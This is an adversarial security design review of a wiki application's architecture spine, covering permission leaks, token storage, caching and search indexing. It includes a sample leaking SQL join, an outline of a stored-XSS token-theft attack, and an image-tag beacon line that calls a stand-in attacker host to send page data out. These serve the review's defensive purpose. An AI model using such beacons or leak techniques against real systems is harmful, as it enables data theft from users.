# Spine Review — Adversarial, Pass 2

**Target:** `ARCHITECTURE-SPINE.md` (WikiDocs, rewritten 2026-08-18)
**Prior pass:** `reviews/review-adversarial.md` (2026-08-17)
**Lens:** verify the seven prior criticals are genuinely closed; then break what the rewrite introduced.
**Context read:** `prd-WikiDocs-2026-08-15/prd.md`, `ux-WikiDocs-2026-08-16/EXPERIENCE.md`

---

## Verdict

The rewrite is a real improvement — four of the seven prior criticals are genuinely closed, and the two structural ones (AD-3/AD-7 tension, redaction anchors) are closed by decisions that were the right decisions. But **AD-14 relocated the security boundary from the Article to the Section and only three of the roughly nine ADs that reference that boundary moved with it.** AD-10 still checks the *article* before minting a media URL. AD-7 still exports a predicate over *articles*. The ER diagram still hangs `FLAG` and `SUGGESTED_CHANGE` off `ARTICLE`. AD-16 still counts *articles*. The result is a spine whose hardest requirement now has two grains and a canonical expression for only one of them — which is the same structural defect the prior pass found, moved down one level to where it is harder to see and more expensive to fix. Separately, dropping the server rendering tier removed five caches and introduced one credential: the SPA now holds a one-hour, structurally unrevokable bearer token in a browser that renders member-authored rich text, and the spine names neither where the token lives nor any sanitization or CSP rule.

Still ship-blocking as a build substrate, but for a shorter and more tractable list than last time.

---

## Part 1 — Status of the seven prior criticals

### C1 (Attack 1b) — AD-7 forbade the join that permission filtering requires — **PARTIALLY CLOSED**

The rewrite adopts the right shape: AD-7 now scopes ownership to *writes* and exports "one canonical security predicate as a composable query fragment"; AD-16 mandates filtering before pagination in SQL and extends it to counts, page sizes, and has-more flags. That resolves the original either/or (duplicate the predicate, or filter after paginating). Three things keep it from being closed:

1. **The layer table contradicts AD-7.** The `repository` row reads: *"May depend on: Drizzle, own module's tables, the shared security predicate."* Composing `visibleArticles(actor)` into a flags-module join requires the flags repository to reference `articles` — **another module's table**, which the layer table does not permit. A builder reading the layer table as normative reverts to Builder B's service-layer filtering, which AD-16 forbids, leaving no legal implementation again. One of the two must be amended.
2. **The predicate is exported from `modules/articles`, not `common/`.** Every module that filters now imports from `articles/`, which the source-tree comment confirms (`articles/ # ... exports the security predicate`). That is a legal cycle magnet: `articles` orchestrates cross-module reads per the layer table (`service` may depend on "other modules' services"), and `flags` imports from `articles`. NestJS resolves it with `forwardRef` and it becomes permanent, exactly as in prior finding 1a.
3. **Nothing constrains *how* the fragment is composed.** See New Hole N2 — this is the largest single gap in the rewrite.

Enforcement is also asymmetric: AD-4 got a named contract test, AD-16 got no enforcement mechanism at all, and AD-3's lint rule still checks only that `actor` is a parameter (prior finding 2c, which the rewrite acknowledges in AD-2b's "and applies filtering internally" but does not make checkable).

### C2 (Attack 2a) — Article title uniqueness is an enumeration oracle — **OPEN BY DECISION (accepted), with residue**

Accepting this is defensible. Forty vetted members, a title rather than a body, and the alternative (level-scoped uniqueness) genuinely is worse for a wiki whose proposition is one stable address per unit of knowledge. The Accepted Risks entry states it honestly, names the rejected alternative, and gives a revisit trigger. Good.

Three pieces of residue the acceptance does not cover:

- **The same trust argument is spent twice.** The title oracle is accepted because "every actor is a vetted team member," and rate limiting is Deferred because "forty authenticated members behind an auth service is a low-abuse surface." Two independent controls waived on one assumption, so they fail together rather than in depth. Compose with the second Accepted Risk: a member removed for cause at 14:00 holds a valid token until 14:59, faces no rate limit, and can enumerate the entire `secret` title space in that window. The three Accepted Risks are each individually reasonable and jointly describe a complete, unmitigated exfiltration of the `secret` title corpus by a departing member. The spine does not compose them.
- **The Deferred rate-limiting entry says it "becomes required if the title oracle is ever exploited in volume."** There is no detection surface. AD-13 logs request ID, actor ID, resource ID, and outcome — a create-collision is a *write precondition failure*, not a denial, and nothing says it is logged or alerted on. The trigger for the mitigation cannot fire.
- **The collision response is unspecified and interacts with AD-4's new default branch.** FR-13 requires the collision be reported before creation, so there is a pre-check. Two concurrent creates with the same title race past the pre-check and one hits the unique index. AD-4's default branch — correctly — makes that an opaque fixed-shape 500. So the one endpoint that is *deliberately* exempt from AD-4's existence-preserving rule is also the one that will intermittently return an unexplained 500 to a legitimate author. The spine should name the create endpoint as an explicit, documented exception to AD-4 rather than leaving a builder to discover the interaction.

### C3 (Attack 2b) — The search index makes redacted vocabulary matchable — **CLOSED**, with two follow-on gaps

AD-17 is the right AD, stated correctly: per-section vectors, level tags, filter in the query and not on the snippet, "a member below a section's level cannot match its text at all." The dictionary attack is dead. Two things it does not settle:

- **"That section's *effective* permission level" is never defined anywhere in the spine.** AD-14 says a Section carries an *optional* level. So `effective` is presumably `coalesce(section.level, article.level)` — but a builder who reads AD-17 literally and stores `section.level` with a default of `everyone` produces a search index in which every unclassified section of a `secret` article is matchable by everyone. See N3.
- **Titles and tags have no home in a per-section index.** FR-31 requires title matches to rank first and tag matches to be included. Titles live on the article row; tags live on a join table. AD-17 says the index is per-section and does not say where titles and tags are indexed, nor does it forbid an article-level vector (the prior pass's AD-15 did forbid one; the rewrite dropped that clause). A builder who adds `articles.title_search_vector` alongside the section vectors has satisfied AD-17 as written and reopened the article-level aggregate.

### C4 (Attacks 3a/3b) — Next.js's five caches and undefined token transport — **CLOSED as to shared caches; the token question is now WORSE**

Dropping Next.js deletes the Full Route Cache, the Data Cache, `use cache`, ISR, and the Router Cache outright. AD-5's rewrite is materially stronger: `private, no-store` on grant-shaped responses, no CloudFront behaviour keyed without actor identity, and ETags explicitly not derived from filtered result sets (which closes prior finding 2d's covert channel *for ETags* — though not for the revision list; see N7). The class of attack is closed.

But the prior pass's other half of 3b — *where does the token live* — is not answered, and the SPA makes it a sharper question rather than a softer one. See N5. Two smaller residues:

- **AD-5 permits "cached per actor."** On the shared shop laptop the PRD's own narrative describes, "per actor" is a licence. A builder persisting the client store (`persistQueryClient` with key `wikidocs-cache-${sub}`, or any of the several React data libraries that persist to `localStorage` by default) is compliant with AD-5 as written and leaves `secret` article bodies on the shop laptop indefinitely, surviving logout, keyed by a `sub` that is not a secret. AD-5 needs "per actor **and cleared on sign-out, never persisted to disk**," or simply "not at all" for grant-shaped content.
- **Reclassification invalidation (prior 3d) is gone with no replacement.** `no-store` covers the shared caches, but the client store above and any in-memory store held across an FR-8 reclassification keeps serving. The prior pass's 60-second ceiling on grant-shaped caches was dropped and nothing replaced it.

### C5 (Attack 4a) — `Edit` at a lower level defeats the FR-19 split — **PARTIALLY CLOSED: the read leak is closed, the destruction is wide open**

AD-14's closing sentence is exactly right and is the best sentence in the rewrite: *"a member with `Edit` at `everyone` never receives a `secret` section to render, diff, or roll back."* Combined with AD-15's "diffs are filtered by section level like any other read," the **leak** branch of all three sub-attacks (diff, rollback, approval) is closed.

The **destroy** branch is untouched. The prior finding was explicit that every write path by a below-level actor either leaks the section *or destroys it*, and that there is no third outcome unless section-scoped patching is specified. The rewrite closes the leak and specifies nothing about the write, and the Deferred list files the question as future work: *"Section-level editing permissions. v1 redaction is read filtering (AD-14). Who may edit a section below their level is not decided."* That deferral is not available — the decision is forced the first time anyone rolls back or approves. See N4, which is the single most important finding in this pass.

### C6 (Attack 4b) — Redaction anchors have no defined storage and lose fail-open — **CLOSED**

AD-14 kills this cleanly. Sections are rows with stable identities; nothing is matched by heading text or ordinal position; there is no parse step to detach. This is the rewrite's strongest move and it retires prior AD-22 and AD-23 (redaction at the repository boundary) in one stroke, because a row that is not returned cannot be serialized.

Two consequences the rewrite did not follow through on: the *ordering* of those rows is now a channel (N1), and FR-33's heading-derived, depth-nested TOC does not obviously survive a flat row model (N1c).

### C7 (Attack 7a) — Preview environments + dev issuer + no dev RDS — **CLOSED as to composition; PARTIALLY CLOSED as to mechanism**

The composition is broken decisively: "There is no dev RDS instance and no preview environment that targets production," plus AD-18's "there is no environment in which both are trusted" and `tools/dev-auth/ # never deployed (AD-18)`. The three-facts-compose-into-a-bypass finding is dead.

The mechanism is weaker than the finding asked for:

- **AD-18 says production trusts "a single *configured* JWKS URL,"** and the Conventions table says configuration is "environment variables via Lambda config." The prior pass asked specifically for compiled-in or Secrets Manager with an explicit issuer allow-list, plus a **startup assertion that fails hard** if a dev issuer appears in the trust list, precisely because an env var is one console edit from a bypass. Neither the pinning nor the assertion survived.
- **AD-18 pins the key source, not the token's issuer or audience.** AD-8 says grants are "namespaced per application" — meaning other applications in the team's network get tokens signed by the same auth service and therefore the same JWKS. Verifying the signature against the right JWKS is not the same as rejecting a token minted for a sibling application. Nothing in the spine requires `iss`/`aud` validation or requires that a token lacking the WikiDocs grant namespace be rejected rather than treated as a member with no grants.
- **Prior finding 7d (fail-closed claim handling) was not adopted at all.** No AD says a missing, malformed, or unrecognised grant claim resolves to `None`, and none says WikiDocs re-clamps FR-6's non-increasing rule locally. With the dev issuer now structurally excluded, this is the largest remaining hole on the auth path, and it is the same sympathetic mistake as before: defaulting a missing claim to `view` makes local development work.
- **Nothing governs the client's build-time config.** The SPA is a static bundle; its API base URL and any auth endpoint are baked in by Vite at build time. AD-18 governs the server's trust list. A dev-configured bundle published to the production S3 origin is not covered by anything in the spine.

**Summary:** 3 closed (C3, C6, C4-as-scoped), 3 partially closed (C1, C5, C7), 1 open by deliberate decision (C2).

---

## Part 2 — New holes

### N1 — Section ordering, anchors, and the TOC threshold are three enumeration oracles that AD-14 created — **CRITICAL**

AD-14 claims a withheld section is "structurally absent." An ordered set of rows requires an ordering column, and the ordering column is not absent.

**N1a — the ordinal travels with the row.** A `sections` table needs `position` (an int, or a fractional sort key for reordering). The repository returns visible rows; the DTO serializes them; `position` is on the row. A below-level reader receives:

```json
[{"id":"...","position":1},{"id":"...","position":2},{"id":"...","position":5}]
```

The gap between 2 and 5 is a direct count of the withheld sections and their exact location in the document. AD-14 says nothing about re-deriving the ordinal after filtering, and AD-16 governs pagination counts, not intra-payload ordinals. EXPERIENCE is explicit that a redacted section leaves **"no placeholder, no gap"** — the rewrite satisfies the placeholder half and defeats the gap half with a column it never mentions. If the sort key is fractional (`0.5`, `1.5`, the usual reorder trick), the leak is worse: the *values* encode how much material sits between two visible sections.

**N1b — the anchor is the same channel.** FR-33 requires TOC entries to link to their section, so each returned section carries an anchor. If the anchor is `#s-5` (position-derived) the gap reappears in the URL bar. If it is a content-derived slug the prior pass's AD-23 wanted, it is safe — but AD-14 never says which, and a position-derived anchor is the obvious implementation once sections are rows with positions. UUIDv7 section IDs are additionally time-ordered by convention, so consecutive returned IDs disclose a creation-time gap; weak, but free.

**N1c — FR-33's threshold is an oracle nobody will notice.** FR-33: *"The table of contents renders only when the Article has three or more headings; below that it is absent, not empty."* AD-14 derives the TOC from the returned sections. Now: an article with two `everyone` sections and one `secret` section. If the threshold is evaluated over **all** sections (the natural reading of "the Article has three or more headings" and the natural implementation, since the article-level count is one cheap query), a below-level reader gets a two-entry TOC — and the mere *presence* of the TOC on a two-heading article tells them a third heading exists. If it is evaluated over the visible set, the reader gets no TOC at all and a cleared reader gets one, which is correct. AD-16's "filtering precedes counting" is written about pagination and result totals; nobody will read a UI render threshold as a count. This is a one-line rule and it is missing.

**N1d — AD-12 invites two code paths in one payload.** AD-12 enumerates the article response as "article + visible sections + tags + permission + TOC together." Listing `sections` and `TOC` as separate payload members, when AD-14 says the TOC is *derived from* the returned sections, is an invitation to assemble the TOC from a second query. One builder derives it correctly; one builder writes `getTocForArticle(actor, articleId)` — actor-first, AD-3-compliant, and returning all headings.

**What the spine needs:** section order is expressed as array position in the response and nothing else; no ordinal, sort key, or position-derived anchor crosses the API boundary; anchors are content-derived slugs; every threshold, count, and derived structural value on the article surface — TOC visibility, "N sections", word count, reading time — is computed over the visible section set only; and the TOC is a projection of the returned sections in code, not a field.

### N2 — The canonical predicate has no composition contract, and there is no section predicate at all — **CRITICAL (structural)**

Two defects with one root.

**N2a — "composable query fragment" does not say where it may appear.** AD-7 permits other repositories to "compose it into their own joins," and AD-16 requires only that it be "inside the query, before `LIMIT`/`OFFSET`." Every one of the following satisfies AD-3, AD-7, and AD-16 as written and leaks:

- **In a `LEFT JOIN ... ON`.** The flag queue for FR-26 is naturally written as
  ```sql
  SELECT f.*, a.title FROM flags f
  LEFT JOIN articles a ON a.id = f.article_id AND <visibleArticles(actor)>
  ORDER BY f.created_at DESC LIMIT 20;
  ```
  The predicate is composed, not copied. It is inside the query, before `LIMIT`. And it returns every flag row in the system with `a.title` null for invisible articles — so a member holding `None` at `secret` sees N queue entries with blank titles, each carrying the flagger's comment, which per FR-25 quotes the passage the flag anchors to. The count is a filtered count over the *wrong relation*.
- **Disjunctively.** "Show me my own flags" is a certain product request. `WHERE <visibleArticles(actor)> OR f.raised_by = :actorId` is the one-line implementation, and it re-exposes any article the actor flagged before FR-8 reclassified it upward.
- **In the SELECT list.** `SELECT a.*, <visibleArticles(actor)> AS can_see FROM articles a` — a "composable fragment" used for UI badging. Returns every row, tagged.
- **Negated.** A maintenance query for "articles carrying no tags" or "tags with no overview article" (FR-17's landing-page invariant) composes the predicate under `NOT EXISTS` and inverts its meaning.

AD-7 needs to state that the fragment is a **row-restricting predicate** that appears conjunctively in `WHERE`, or in an `INNER JOIN ... ON` where the joined relation is required; never in a `LEFT JOIN`/`FULL JOIN` `ON`, never under `OR` or `NOT`, never in a projection. That is checkable by a test that enumerates queries; "composable" is not.

**N2b — the predicate covers articles; the security boundary is now sections.** AD-7's own closing sentence is the tell: *"There is exactly one expression of 'which articles may this actor see.'"* After AD-14, the question that matters is *which **sections** may this actor see* — and that question is asked by AD-15 (diffs), AD-17 (search), AD-10 (media), AD-12 (the bundled article read), the TOC, flags anchored to passages, and suggested-change previews. The spine gives none of them anything to compose. So each re-derives the section clause by hand: the six-divergent-copies problem AD-7 exists to prevent has migrated one level down, to the grain that carries the harder requirement and where a missing clause is a content leak rather than a metadata leak. The prior pass's finding was that the predicate had no shared home; the rewrite gave one predicate a home and left the other homeless.

### N3 — Nothing floors a Section's level at its Article's, and AD-17 filters on section level alone — **CRITICAL**

AD-14: a Section has "an optional permission level." No invariant says `section.level >= article.level`. So a `secret` article may contain a section marked `everyone`, and the schema permits it.

Now read AD-17 exactly as written: *"Postgres full-text search indexes each section separately, tagged with that section's effective permission level... A member below a section's level cannot match its text at all."* The filter is expressed **in terms of the section's level only**. A member holding `None` at `secret` searches `stall margin`, matches the `everyone`-marked section inside the `secret` article, and the result names the article it belongs to (FR-31: "Results indicate which Article each hit belongs to"). The `secret` article's title, existence, and a fragment of its body have been served to a `None`-granted member through the search surface — the exact scenario FR-3 and the product's hardest requirement forbid, arrived at by implementing AD-14 and AD-17 as written.

The same shape hits every other section-grain read: a flag anchored to that section, media embedded in it (N6), a diff of it. The article-level guard (AD-2a) saves the direct article read and nothing else, because AD-14's whole point is that section rows are filtered on their own terms.

Two things are missing, both one line: (1) **a section's effective level is `max(section.level, article.level)`** — the section level may only *raise*, never lower, and this is a database check constraint, not a convention; (2) **"effective permission level" is defined in the Conventions table**, since AD-17 uses the term and the spine never defines it.

The reverse question also needs an answer and does not have one: **may a member set a section to a level above their own ceiling?** FR-7 forbids creating an *article* above the actor's ceiling. Nothing says the same for a section. A member with `Edit` at `everyone` marking a section `secret` creates content at a level they cannot read, cannot subsequently edit, and has removed from every reviewer below `secret` — a self-inflicted permanent hole in the article, and a way to hide content from the people responsible for it.

### N4 — A below-level rollback or approval has three compliant implementations; one destroys `secret` content and one reverts it invisibly — **CRITICAL**

AD-15: *"a Revision captures the full ordered set of sections at one save."* AD-6: rollback appends rather than deletes. AD-14: a below-level actor "never receives a `secret` section to render, diff, or roll back." Compose them and ask what row set the append writes.

A member with `{secret: None, everyone: Edit}` rolls back an `everyone`-level article — which contains one `secret` section — to revision 7. Three implementations, all satisfying AD-6, AD-14, AD-15, AD-16:

- **(a) Snapshot r7 verbatim as the new head.** Restores the `secret` section as it stood at r7, silently reverting every later edit a cleared editor made to it. The actor caused a change to content they cannot see and cannot be warned about, because warning them would name it.
- **(b) Write the actor's visible projection as the new section set.** The `secret` sections are gone from the live article. AD-6 preserves them in history, which is not the point — the live article is what readers read, the rightful readers lose the content, the actor cannot know they did it, and nobody below `secret` can see that anything is missing. This is the prior pass's finding 4a-item-2, unchanged, and it is the *most likely* implementation because "the revision is the section set, so write the section set" is what AD-15 says.
- **(c) Splice — restore visible sections from r7, carry forward invisible sections from head.** Correct, and it requires two things AD-15 does not provide: stable section identity across revisions, and a rule for where carried-forward hidden sections land in the new ordering.

The identical fork governs FR-23 approval. A `Comment@everyone` member authors a suggested change against the redacted projection; approval writes a Revision. Branch (b) deletes the `secret` sections; branch (a) is not even available since there is no prior snapshot to restore. And the reviewer may be *above* the submitter: a `secret`-cleared reviewer opens the suggested change and the diff shows the `secret` sections being deleted, which is at least visible — but a reviewer at `everyone` sees a clean diff and approves the deletion blind.

The Deferred entry ("who may edit a section below their level is not decided") reads as a scope cut. It is not: rollback (FR-20) and approval (FR-23) are both in §8.1 MVP scope, and both force the decision on day one. The spine must either specify **section-scoped patching** (a write by an actor who cannot see every section is applied only to the sections they could see; withheld sections are carried forward untouched, unread, and at their existing ordinal) or state the fallback the prior pass offered — an article carrying a redacted section is editable only by members at or above the highest section level in it, enforced server-side. Either is fine. The ambiguity is not.

**The ordering half of (c) is its own unsolved problem.** A below-level editor reorders the visible sections. Hidden sections were interleaved between them. Their new positions are undefined, the editor cannot be shown them, and any answer either moves content the actor cannot see or silently refuses a reorder for a reason that cannot be explained.

### N5 — The SPA holds a one-hour unrevokable bearer token in a browser that renders member-authored rich text, and the spine names no storage, no sanitization, and no CSP — **CRITICAL**

AD-1 says *"the client bundle is static and contains no credentials."* That sentence is true about the bundle and false about the running application, which holds the only credential in the system that matters. A builder can read it as "nothing here to protect."

**Storage is unspecified.** With `Authorization: Bearer` from a browser SPA the token must be JS-reachable: `localStorage`, `sessionStorage`, or in-memory with a refresh cookie. `localStorage` is the default choice and it survives tab close, is readable by any script on the origin, and holds a token that AD-9 says **cannot be revoked for up to an hour**. On the shared shop laptop the PRD describes, it also survives the next member sitting down.

**The rich-text editor is a cross-level stored-XSS vector, and the spine has no content-sanitization AD.** FR-14 requires rich text — headings, tables, lists, links, media. That content is authored by members, stored, and rendered in every reader's browser. A member holding `Edit` at `everyone` — the most common grant on the team per FR-6's own example — plants a payload in an `everyone` article that every member reads. It executes in the browser of a `secret`-cleared lead, with that lead's token in scope, and can walk the entire `secret` corpus through the API on the lead's behalf. **Every server-side control in this spine — AD-2's three enforcement points, AD-14's row filtering, AD-16's SQL-side filtering — is bypassed, because the requests are the lead's own and pass every check.** No AD covers sanitization, output encoding, the allowed node/attribute set, or `dangerouslySetInnerHTML`. Dropping the server rendering tier removed the caches and put the whole permission model behind a single client-side XSS.

**No CSP.** A static bundle behind CloudFront is the *easiest* deployment in which to enforce a strict `Content-Security-Policy` via a response-headers policy — no inline scripts, no `unsafe-eval`, `connect-src` limited to the API origin, `img-src` limited to the media origin. Nothing in the spine mentions it. And FR-16's inline images mean an editor can write `<img src="https://attacker.example/beacon?...">` into an `everyone` article: without an `img-src` restriction that is an exfiltration channel that fires for every reader, including the presigned URLs and article content the page holds, with no script required.

**AD-5's guarantees do not extend to the SPA's own state.** See C4's residues: "cached per actor" permits persisting grant-shaped content to disk keyed by `sub`.

**Does AD-5 still hold without a server rendering tier?** Yes, and more easily — the shared-cache class it was written against is mostly gone. What it no longer covers is the client, which is now where all rendering happens and where all filtered content lands.

### N6 — AD-10 mints media URLs after checking the *article*; AD-14 moved the boundary to the *section* — **CRITICAL**

AD-10, unchanged from the pre-rewrite spine: *"The API verifies permission on the **containing article**, then issues a presigned URL."* The ER diagram in the same document, changed by the rewrite: `SECTION ||--o{ MEDIA : "embeds"`.

A member with `View` at `everyone` on an article whose `secret` section embeds a wiring diagram and a supplier PDF requests those objects. AD-10's check passes — they hold permission on the containing article — and the API mints presigned URLs. FR-16 promises media "inherits the access rules of its containing Article," which was correct when the article was the unit and is now the wrong unit. This is a straight content leak of images and PDFs out of redacted sections, produced by implementing AD-10 exactly as written, and the Capability Map reinforces it by governing FR-16 with AD-10 alone and never mentioning AD-14.

Three attached gaps, all previously raised and none adopted:

- **AD-10 still gives no number.** "Short enough to be useless if shared" is not a constraint. Presigned URLs are unauthenticated bearer capabilities with no actor binding and no revocation; the TTL is the entire bound, so it has to be a figure in the spine.
- **Nothing says the URL is minted per request and never stored.** If a builder writes the presigned URL into the article's content document at upload time — the obvious way to make AD-12's one-request goal work for a body full of images — it is permanent, survives reclassification, survives revocation, and lands in any response.
- **Access logs.** CloudFront and S3 access logs record full request URIs including presigned signatures and article identifiers. AD-13 governs application logs and says nothing about infrastructure logs, which are where the URLs actually land.

### N7 — `FLAG` and `SUGGESTED_CHANGE` still hang off `ARTICLE`; AD-19 institutionalizes write-time notification prose — **HIGH**

**N7a — flags are article-grained in a section-grained model.** The ER diagram: `ARTICLE ||--o{ FLAG`. FR-25 anchors a flag to a specific passage, which after AD-14 is a passage *in a section*. A member cleared for `secret` flags a passage inside a `secret` section. FR-26 shows open flags to everyone holding `Edit` at the *article's* level — the `everyone`-Edit majority. The flag's anchor and comment quote the withheld passage into the flag queue. AD-13 keeps it out of logs; nothing keeps it out of the two surfaces built to display it. A flag must carry the effective level of the section it anchors to and be excluded from queues, counts, and notifications below it. The same applies to `SUGGESTED_CHANGE`.

**N7b — AD-19 forces the grant mirror that nothing else permits.** AD-19: *"notifications are written by the action producing them."* FR-35 requires new flags to notify "Members who can edit the Article." Writing that notification at the moment the flag is raised requires WikiDocs to answer **"who holds `Edit` at this level?"** — and AD-8 gives it only the *requesting* actor's claims, with no auth call on the request path and no directory endpoint anywhere in the spine. The only way to satisfy AD-19 and FR-35 together is to accumulate every grant triple WikiDocs has ever seen in a token into a local `members` mirror. That mirror is stale by construction, it is what the fan-out queries, and it extends AD-9's stated one-hour staleness bound to *unbounded* for exactly the surface that names `secret` articles to people. FR-22's reviewer picker ("only Members holding `Edit` at that Article's level are assignable") has the identical requirement. **AD-19, written to prevent a builder inventing a queue, has instead mandated a grant mirror** — and the composition is invisible because AD-19 and AD-8 are four ADs apart and neither mentions the other.

**N7c — write-time prose survives reclassification.** "D. Alvarez flagged a passage in **2027 Rear Aero Package**" composed and stored at write time outlives any later FR-8 reclassification. FR-35's own consequence — "a Flag on a `secret` Article produces no notification for a Member granted `None` there" — is only achievable if recipient permission is evaluated at *read* time, since it cannot be known at write time whether the recipient will still be permitted when they look. AD-19 as written forecloses read-time evaluation.

### N8 — AD-15 does not say what a section snapshot carries, and the diff filter has no defined level — **HIGH**

The ER diagram distinguishes `SECTION` (live) from `SECTION_SNAPSHOT` (captured by a Revision). AD-15 says a Revision "captures the full ordered set of sections" and stops.

- **Does the snapshot copy the level, or reference the live section?** If it references, a section *deleted* in a later revision has no live row, so the diff filter joins to nothing. `LEFT JOIN sections s ON ... WHERE s.level_ord <= :ceiling` excludes it (fails closed, acceptable but silently drops history); `coalesce(s.level_ord, 0)` — an entirely natural defensive default — **fails open and renders deleted `secret` content to everyone**. AD-14's fail-closed posture is stated for live reads and nowhere for history.
- **Which level filters a diff across a level change?** A section is `everyone` at r7 and reclassified to `secret` at r12. Diffing r7 against r12 for a below-level actor: filtering by the level recorded *at r7* shows the content in the clear; filtering by the *current* level hides it. The PRD's own FR-8 assumption says revisions retain the level they were written under — which, applied here, is the leaking branch. Nothing in the spine notices that the PRD's history-classification assumption becomes a live content leak once sections are rows.
- **Section identity across revisions is required and never stated.** N4's splice branch, AD-15's diffs, and flag re-anchoring all need it. AD-15 says "ordered set," which is a positional concept.

### N9 — Prior finding 2d is only half closed: the revision list still reports secret-section activity — **HIGH**

AD-5 now says ETags are not derived from filtered result sets, which closes the covert half. The overt half is untouched and AD-15 makes it easier to produce: a revision whose changes lie *entirely* in a `secret` section is now a first-class, trivially-created object. FR-19 gives the revision list — author, timestamp, count — to every `View`-level reader. That reader sees a new row bearing the Brakes lead's name and today's date against an article whose visible content is byte-identical to yesterday's. They learn *that* the withheld section was edited, *by whom*, and *when*, and the running count tells them how much churn it carries. The prior pass's AD-16 ("a Revision whose diff touches only withheld sections is absent from that actor's revision list, and does not advance that actor's last-edited timestamp") was not adopted, and AD-16's number was reused for something else.

The same defect governs the article's "last edited" timestamp — which UJ-4's entire climax turns on — and any per-actor `ETag`, which AD-5 now forbids deriving from filtered sets without saying what it *should* be derived from.

### N10 — AD-6's conflict flow is a surface AD-15's filtering does not reach — **HIGH**

AD-6 now rejects a write whose base revision has been superseded, and routes it into UJ-5's reconcile. Good, and it closes the prior pass's 1a precondition gap. But the head advances on **any** save, including one that touched only a `secret` section. So:

A member with `Edit@everyone` opens the editor at 14:02. A cleared editor saves a `secret`-section-only change at 15:47. At 16:10 the first member saves and is refused. FR-14 requires the conflict notice to name *who saved and when*, and requires **both versions to render side by side as peers**. Two outcomes, both bad:

- The reconcile view renders the actual stored versions → the `secret` section appears in the "theirs" pane. AD-14's promise is defeated on a surface AD-15 never mentions.
- The reconcile view renders filtered projections → the member sees two *identical* documents, is told "D. Alvarez saved at 15:47," and is blocked from saving with no visible difference to reconcile. FR-14's "the Member copies across what they need" is unperformable, and the notice is a direct disclosure of who edited the withheld section and when — N9 promoted from a history tab to a modal.

There is also a liveness consequence: a below-level editor can be blocked indefinitely by churn they cannot see and cannot resolve. AD-6's precondition should be evaluated against **the actor's visible section set** — a save conflicts only if a section the actor can see has changed — which requires the per-section identity of N8.

### N11 — The two architecture diagrams disagree about whether CloudFront fronts the API — **HIGH**

Invariants diagram: `B -->|"JWT bearer"| G["API Gateway"]` — the browser calls API Gateway directly, CloudFront serves only the bundle.
Deployment diagram: `P0["CloudFront"] --> P2["API Gateway"] --> P3` — CloudFront fronts the API.

AD-5 sides with the second (*"never fronted by a CloudFront behaviour with a key that omits actor identity"*), which means the invariants diagram — the one at the top of the Invariants section — is wrong. This is not a cosmetic inconsistency:

- **If the API is a second origin on the SPA's distribution**, behaviour ordering decides everything. The default behaviour is `/*` → S3 with a long TTL and a cache policy that ignores `Authorization` (this is what `CachingOptimized` does, and it is the default anyone reaches for on a static site). A misordered or missing `/api/*` behaviour serves API responses out of that policy: one member's `secret` article body cached at the edge and served to the next requester of the same path. `Cache-Control: private, no-store` from the origin protects this *only* if the cache policy honours origin headers, which `CachingOptimized` with a min-TTL override does not.
- **CloudFront's default is not to forward `Authorization`.** Several managed cache and origin-request policies strip it. The failure is either total (every request 401s) or subtle (the header forwards but is absent from the cache key — the leak above).
- **If the browser calls API Gateway directly**, the deployment is cross-origin and the spine states no CORS policy, no allowed-origin list, and no rule against `Access-Control-Allow-Origin: *` with credentials. Two builders build two different deployments from one document.

Also: "the static bundle and Grant-independent assets cache freely." `index.html` is part of the bundle and must *not* cache freely, or a returning member runs a stale client — including a client with a patched XSS sink — for the life of the TTL. The convention is hashed immutable assets plus a no-cache `index.html`; the spine says the opposite.

### N12 — AD-16 governs pagination but not the aggregates AD-14 created — **MEDIUM-HIGH**

AD-16 is correct about `LIMIT`/`OFFSET`, totals, and has-more flags. The aggregates that matter after AD-14 are at a different grain:

- **Search result totals cross grains.** Sections are the matched rows; articles are the results. `COUNT(*)` over matched sections tells a below-level member how many *sections* matched, which for a partially-redacted article differs by actor even when the article list does not. The count must be `COUNT(DISTINCT article_id)` over the section-filtered set, and de-duplication must happen before `LIMIT` — a `DISTINCT ON` after `LIMIT 20` returns fewer than twenty articles, which is prior finding 1b's short-page leak reintroduced inside a single query that AD-16 approves.
- **Rank is an aggregate too.** `ts_rank` summed or maxed across an article's sections must run over visible sections only, or an article's *position* in the result list is a function of withheld content — the prior pass's point, closed for matching by AD-17 and not restated for ranking.
- **FR-30 Random Article lost its AD entirely.** The prior pass proposed sampling over a pre-filtered set; the rewrite has no AD for it, and the Capability Map routes FR-27–FR-30 to AD-3, AD-12, and AD-16, none of which supplies a sampling mechanism. FR-30's promise — "no timing or response difference reveals that eligible-but-inaccessible Articles were skipped" — is now unaddressed and unmentioned. The two natural implementations (offset against a global total; `id > random()` scan) leak by empty-response rate and by latency respectively.
- **AD-4 quietly dropped "timing"** from its prevention clause while PRD §5 and FR-30 still promise timing indistinguishability. Dropping an unverifiable promise is the right instinct; dropping it silently while the PRD still makes it is not. Say that timing is out of the threat model.

### N13 — Smaller, but two builders will diverge — **MEDIUM / LOW**

- **No `audit/` module.** PRD §5 requires reclassification, approvals, rollbacks, and flag resolutions to be recorded with actor and timestamp; FR-8 says so explicitly; AD-13 forbids putting them in logs. The source tree lists seven module directories and none is `audit/`, so audit has no owner and AD-7 has nothing to bind. Audit rows reference `secret` articles, so reading them needs the same filtering as anything else — PRD Open Question 6 remains unanswered here.
- **Section-level classification has no rule.** Who may set or change a section's level, whether it may exceed the actor's ceiling (N3), and whether the change is audited.
- **AD-19 vs FR-24 elapsed-time gate.** "Submitter-triggered with an elapsed-time gate" is correct and cheap. But FR-24's three days are measured from *assignment*, and if the submitter never returns the reminder never fires — which is PRD Open Question 8's exact concern, now architecturally guaranteed rather than merely likely. Worth stating as an accepted consequence.
- **Transaction boundaries across modules.** `FlagsService.raise()` calls `NotificationsService.create()` per AD-7 and AD-19. Same transaction or not? Drizzle transactions do not cross service boundaries by themselves, so the default is a silently lost notification.
- **Idempotency on save.** AD-6 is append-only with a base-revision precondition, so a double-submit writes one revision and then conflicts the second against the first — surfacing UJ-5's reconcile UI against yourself. A request idempotency key is one line.
- **AD number collision with the prior review.** The rewrite reuses AD-14 through AD-19 with meanings entirely different from the prior pass's proposed AD-14 through AD-19 (uniqueness-never-discloses, section-granular search, derived metadata, cross-references, no-grant-mirror, notifications-store-references). Anyone cross-referencing the review against the spine will silently mis-map six decisions. Worth a note in the spine.
- **The client's unauthenticated shell.** FR-1 says no route serves content without a session. A static SPA serves its shell to anyone who requests the CloudFront origin, by construction. That is almost certainly fine — the shell has no content — but the spine should say so, because it is the first thing a reviewer will flag and the second thing a builder will "fix" wrongly.

---

## What to change, ranked

| # | Change | Severity |
|---|---|---|
